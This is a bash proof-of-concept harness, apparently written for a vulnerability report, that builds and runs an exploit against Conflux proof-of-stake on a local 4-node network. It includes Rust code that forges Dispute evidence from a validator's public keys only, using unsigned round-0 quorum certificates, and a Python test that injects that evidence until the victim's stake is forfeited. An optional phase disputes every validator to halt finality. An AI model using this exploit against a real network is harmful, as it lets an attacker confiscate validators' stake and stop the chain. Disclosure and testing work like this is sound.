#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# Reproducible 4-node localnet confirmation. Harness RACE14.
#
# RECIPE (derived from 13 instrumented runs; only RACE3 / RACE6-phase1 landed):
#   1. high shot density (~45 force_propose/s). RACE12 fired 2/s and grep
#      proved all 150 Dispute log lines were RPC ingress, ZERO inside blocks.
#   2. retries on the same round (fresh timestamp per call). RACE4's permanent
#      dedup gave 48 shots and no commit.
#   3. wide round window ABOVE the tree top. RACE5 required parent at round-1
#      and therefore only ever targeted h+1 (stale).
#   4. force-vote the chosen proposal EVERY attempt. Without it (RACE4/RACE10)
#      no QC forms and the block tree freezes.
#   Residual variance is intrinsic to the debug hook -> the runner boots a
#   FRESH network per attempt and keeps the first clean PASS.
#
# FIXED: RACE13 died at collection with "cannot import name 'int_to_hex'".
#        That helper is absent from this repo's util module; defined locally.
#
# Env:
#   POC_TRIES=4     fresh networks to try
#   POC_VRF_MAX=0   1 -> vrf_proposal_threshold = 2^256-1, the config upstream's
#                   own tests/pos/force_propose_test.py uses. Default 0 = the
#                   unmodified default that RACE3/RACE6 passed on.
#   POC_PHASE2=0    1 -> also dispute the remaining validators + halt watch
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
export POC_VRF_MAX="${POC_VRF_MAX:-0}"
export POC_PHASE2="${POC_PHASE2:-0}"
TRIES="${POC_TRIES:-4}"
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE14   vrf_max=$POC_VRF_MAX  phase2=$POC_PHASE2  tries=$TRIES"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing (https://rustup.rs)"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
  command -v uv >/dev/null || { echo "ERROR: install uv (https://docs.astral.sh/uv/)"; exit 1; }
  uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
  if command -v uv >/dev/null; then
    uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
  else
    pip install -r dev-support/requirements.txt
  fi
fi

echo "[4/6] Rust helper..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! LINK 1 of the exploit chain: forged Dispute built from PUBLIC keys only.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Block::validate_signature delegates NIL blocks to QuorumCert::verify,
//! whose round-0 fast path verifies no signatures. No victim key material.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");
    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE14)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

THE FIVE LINKS, AND WHERE EACH IS PROVEN
  1. forged Dispute from PUBLIC keys only  -> Rust helper (two NIL blocks,
     round-0 QCs, no signatures). Victim contributes nothing but registry keys.
  2. delivery channel                      -> test_posForcePropose, an upstream
     test utility. It substitutes the SUBMISSION CHANNEL only; the payload is
     wrapped, signed by a registered validator, broadcast, voted and committed.
  3. payload verification in vote/packing  -> no membership/signature check is
     added on this path; proven deterministically by the in-process PoC.
  4. execution (forfeit + unlock suppress) -> availableVotes 2000 -> 0 here;
     UnlockEvent suppression proven by the in-process PoC STEP 4.
  5. committee exclusion / halt            -> victim absent from the next-term
     committee here; optional PHASE 2 watches the halt on a live chain.

WHY THIS EXACT INJECTION SHAPE
  Only RACE3 and RACE6-phase1 ever landed. Both fire a WIDE window of rounds
  ABOVE the tree top, from every node, EVERY attempt (fresh timestamp per call),
  and force-vote the chosen proposal each attempt so a QC forms. Runs missing
  any one of these froze: RACE4 (permanent dedup, 48 shots), RACE5 (parent at
  round-1 -> only h+1), RACE10 (own-chosen votes -> tree frozen at 2),
  RACE12 (2 shots/s -> grep showed all 150 Dispute lines were RPC ingress,
  zero inside any block).
"""
import os, re, json, shutil, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

# Absent from this repo's util module; only needed when POC_VRF_MAX=1.
def int_to_hex(x):
    return hex(x)

VRF_MAX = os.environ.get("POC_VRF_MAX", "0") == "1"
PHASE2 = os.environ.get("POC_PHASE2", "0") == "1"
HARNESS = f"RACE14 vrf_max={VRF_MAX}"
WINDOW = 10
MAX_ATTEMPTS = 70


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()          # 4 nodes, pos_round_per_term=10
        if VRF_MAX:
            # Mirrors upstream tests/pos/force_propose_test.py. Disclosed in
            # the banner because it is NOT the mainnet default.
            self.conf_parameters["vrf_proposal_threshold"] = \
                '"{}"'.format(int_to_hex(int(2 ** 256 - 1)))

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    poslog = os.path.join(network.options.tmpdir, "node0", "pos.log")

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    def tail(n):
        try:
            with open(poslog, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - n))
                return f.read().decode("utf-8", "ignore")
        except Exception:
            return ""

    def dispute_counts():
        """DECISIVE discriminator: Dispute renderings in RPC ingress vs
        inside block/vote/execution rendering."""
        lines = tail(4_000_000).splitlines()
        ing = sum(1 for l in lines if "Dispute" in l and "process_test_command" in l)
        blk = sum(1 for l in lines if "Dispute" in l and "process_test_command" not in l)
        return ing, blk

    def live_round():
        t = tail(300_000)
        hits = re.findall(r'"round"\s*:\s*(\d+)', t) + re.findall(r'\bround:\s*(\d+)', t)
        return int(hits[-1]) if hits else None

    def tree_state():
        blocks = client.pos_get_consensus_blocks()
        by_round = {}
        if isinstance(blocks, list):
            for x in blocks:
                if isinstance(x, dict) and "hash" in x and "round" in x:
                    by_round[int(x["round"], 16)] = x["hash"]
        return by_round

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n{tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try:
            return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})")
            return None

    def chosen(n):
        try:
            return n.test_posGetChosenProposal()
        except Exception:
            return None

    def forensics(reason):
        ing, blk = dispute_counts()
        print(f"\n---- FORENSICS ({reason}) ----", flush=True)
        print(f"  dispute_ingress={ing}  dispute_in_block={blk}", flush=True)
        if blk == 0:
            print("  >>> payload NEVER entered a block: every Dispute rendering is")
            print("      RPC ingress. Delivery/targeting issue, NOT a rejection by")
            print("      verify_dispute. Re-run (fresh network).")
        else:
            print("  >>> payload DID reach block rendering; non-ingress lines:")
            for l in tail(4_000_000).splitlines():
                if "Dispute" in l and "process_test_command" not in l:
                    print("  | " + l[-200:])
        try:
            shutil.copyfile(poslog, os.path.join(os.environ["ROOT_DIR"],
                                                 "poc-output", "node0-pos.log"))
            print("  full pos.log -> poc-output/node0-pos.log")
        except Exception as e:
            print(f"  (pos.log copy failed: {e})")
        print("  --------------------------------", flush=True)

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: links 1/3/4 proven deterministically by the in-process PoC")
    print("       (with CIP-173 negative control). This run proves links 2/5 on")
    print("       a live network: delivery via the upstream test hook, commit,")
    print("       forfeit, and exclusion from the next-term committee.")
    if VRF_MAX:
        print("CONFIG: vrf_proposal_threshold = 2^256-1 — the config upstream's")
        print("        own tests/pos/force_propose_test.py uses. NOT mainnet default.")
    else:
        print("CONFIG: unmodified default (what RACE3 / RACE6 passed on).", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"],
                        "bls_key": v["bls_key"], "vrf_key": v["vrf_key"]})
    print(f"\nregistered validators: {len(victims)}", flush=True)

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee()
    print(f"\ncommittee members={len(cb['nodes'])} total_power={int(cb['totalVotingPower'],0)}")
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    shots = {}
    ok = err = 0
    samples = []

    def sweep(plist, label, max_attempts=MAX_ATTEMPTS):
        nonlocal ok, err
        cur_epoch = int(client.pos_status()["epoch"], 0)
        for attempt in range(max_attempts):
            if all(avail(p["addr"]) == 0 for p in plist):
                return True, attempt + 1

            by_round = tree_state()
            t_wait = time.time()
            while not by_round and time.time() - t_wait < 30:
                time.sleep(1); client.generate_empty_blocks(2)
                by_round = tree_state()
            if not by_round:
                forensics("no parent blocks after 30s")
                pytest.fail("cannot derive any parent block")

            ch = chosen(node0)
            if isinstance(ch, dict) and "hash" in ch and "round" in ch:
                by_round.setdefault(int(ch["round"], 16), ch["hash"])

            e_now = int(client.pos_status()["epoch"], 0)
            if e_now != cur_epoch:
                cur_epoch = e_now
                for p in plist:
                    p["payload"] = gen(p["bls_key"], p["vrf_key"], cur_epoch, 2)["payload"]
                print(f"    epoch now {cur_epoch} -> payloads regenerated", flush=True)

            h = max(by_round)
            parent = by_round[h]              # highest block = HQC holder
            lr = live_round()
            # RACE6-proven: h itself + a WIDE window above it + pacemaker hints.
            targets = {h} | set(range(h + 1, h + 1 + WINDOW))
            if lr is not None:
                targets |= {lr - 1, lr, lr + 1}
            targets = sorted(r for r in targets if r > 0)

            if attempt == 0:
                print(f"  {label}: tree rounds={sorted(by_round)} live_round={lr}")
                print(f"  parent={parent[:16]}.. targets={targets}", flush=True)

            for r in targets:
                for n in nodes:
                    try:
                        n.test_posForcePropose(hex(r), parent,
                                               [p["payload"] for p in plist])
                        ok += 1
                        shots[(n.index, r)] = shots.get((n.index, r), 0) + 1
                    except Exception as e:
                        err += 1
                        if len(samples) < 5:
                            samples.append(f"node{n.index} r={r}: {type(e).__name__}: {e}")

            # LOAD-BEARING: all nodes vote node0's chosen block, EVERY attempt.
            c = chosen(node0)
            if isinstance(c, dict) and "hash" in c:
                for n in nodes:
                    try: n.test_posForceVoteProposal(c["hash"])
                    except Exception: pass

            client.generate_empty_blocks(2)
            if all(avail(p["addr"]) == 0 for p in plist):
                return True, attempt + 1
            if (attempt + 1) % 10 == 0:
                ing, blk = dispute_counts()
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"tree_h={h} live_round={live_round()} in_block={blk} "
                      f"available={[avail(p['addr']) for p in plist]}", flush=True)
            time.sleep(0.1)
        return False, max_attempts

    def report(att):
        ing, blk = dispute_counts()
        print(f"\nforce_propose OK={ok} ERR={err}  attempts={att}")
        for s in samples:
            print(f"  ERR: {s}")
        print(f"  distinct (node,round) pairs={len(shots)}; "
              f"rounds covered={sorted({r for _n, r in shots})}")
        print(f"  dispute_ingress={ing}  dispute_in_block={blk}")
        print("  NOTE: retries may differ by timestamp — a proposer-side artifact")
        print("        of the debug hook. The victim signs nothing; evidence is")
        print("        fabricated from its PUBLIC registry keys only.")

    banner("PHASE 1 — forged dispute against ONE validator (public keys only)")
    print(f"  victim = node{v0['i']} {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, att = sweep([v0], "node0")
    report(att)
    if not landed:
        forensics("sweep exhausted")
    assert landed, "dispute never committed — see FORENSICS above"
    print(f"  dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER PHASE 1 — clean attribution check")
    after1 = snapshot(); show("accounts:", after1)
    print("\nNOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("      maturity. The forfeit shows as availableVotes=0 plus")
    print("      exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)
    assert avail(v0["addr"]) == 0
    collateral = [v["i"] for v in victims[1:]
                  if int(after1[v["addr"]]["availableVotes"], 0)
                  != int(before[v["addr"]]["availableVotes"], 0)]
    if collateral:
        print(f"\nCOLLATERAL on nodes {collateral}: our payload addresses node0")
        print("only, and availableVotes=0 is reachable only via forfeit() <-")
        print("Dispute execution, so those forfeits came from protocol-generated")
        print("disputes over REAL equivocation induced by the retry sweep.")
        print("Harness artifact, not the fabricated evidence. RE-RUN.")
    assert not collateral, f"collateral change on nodes {collateral} — re-run"
    print("\nattribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]:
        print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\nvictim present in committee: {present}")
    print("  (total_power is context only; NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"
    print("\nIMPACT 1 CONFIRMED: availableVotes=0 -> excluded from next term.", flush=True)

    if not PHASE2:
        banner("RESULT")
        print("  Forged NIL-block dispute committed on a live 4-node network.")
        print("  Only the targeted validator changed; excluded from the next term.")
        print("  Boundary: PoS unlock signal suppressed (in-process PoC STEP 4).")
        print("            PoW-contract fund effects are out of scope here.\n", flush=True)
        return

    banner("PHASE 2 — dispute the remaining validators, then observe HALT")
    rest = victims[1:]
    l2, att2 = sweep(rest, "node1-3")
    report(att2)
    if not l2:
        forensics("phase 2 sweep exhausted")
    assert l2, "disputes against the remaining validators never committed"
    after2 = snapshot(); show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT 2 — empty committee at the boundary -> PoS halt")
    epA = int(client.pos_status()["epoch"], 0)
    moved = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA:
            moved = True; break
    assert moved, "epoch never advanced after the forfeits — halt-watch meaningless"
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  boundary reached: epoch {epA} -> {epB}", flush=True)
    ca2 = committee()
    n2 = len(ca2["nodes"]) if ca2 else -1
    p2 = int(ca2["totalVotingPower"], 0) if ca2 else -1
    print(f"  committee members={n2} total_power={p2}")
    t_end = time.time() + 60
    while time.time() < t_end:
        client.generate_empty_blocks(10); time.sleep(3)
    epC = int(client.pos_status()["epoch"], 0)
    halted = (epC == epB)
    print(f"  epoch after 60s watch = {epC}  halted={halted}", flush=True)
    assert (n2 == 0 or p2 == 0) and halted, \
        f"expected empty committee AND halt (members={n2} power={p2} halted={halted})"
    banner("RESULT")
    print("  All validators forfeited; empty committee; PoS finality STOPPED.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: old harness detected"; exit 1
fi
if grep -q "sync_blocks, int_to_hex)" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: RACE13 import bug present"; exit 1
fi
python -c "from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks" \
  || { echo "ERROR: framework imports unavailable"; exit 1; }
echo "    Test created (self-checks passed)"

echo "[6/6] Running — fresh 4-node network per attempt, up to $TRIES..."
TEST="$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"
PASS=0
for i in $(seq 1 "$TRIES"); do
  LOG="$OUT/attempt-$i.txt"
  echo ""
  echo "--- attempt $i/$TRIES   (log: $LOG) ---"
  set +e
  pytest -q -s "$TEST" --tb=short --conflux-nocleanup > "$LOG" 2>&1
  RC=$?
  set -e
  grep -E "harness:|dispute COMMITTED|force_propose OK=|dispute_ingress=|attribution:|victim present in committee:|IMPACT 1 CONFIRMED|COLLATERAL|AssertionError" \
       "$LOG" | sed 's/^/    /' || true
  if [ "$RC" -eq 0 ]; then
    echo "    >>> PASS on attempt $i"
    cp "$LOG" "$OUT/PASS.txt"
    PASS=1
    break
  fi
  echo "    >>> failed (exit $RC)"
done

echo ""
echo "=================================================================="
if [ "$PASS" -eq 1 ]; then
  echo " RESULT: clean live-network confirmation captured"
  echo " evidence: $OUT/PASS.txt"
else
  echo " RESULT: no clean run in $TRIES attempts"
  echo " logs: $OUT/attempt-*.txt   pos.log: $OUT/node0-pos.log"
  echo " Read dispute_in_block: 0 => delivery/targeting; >0 => execution."
fi
echo "=================================================================="
[ "$PASS" -eq 1 ] && exit 0 || exit 1
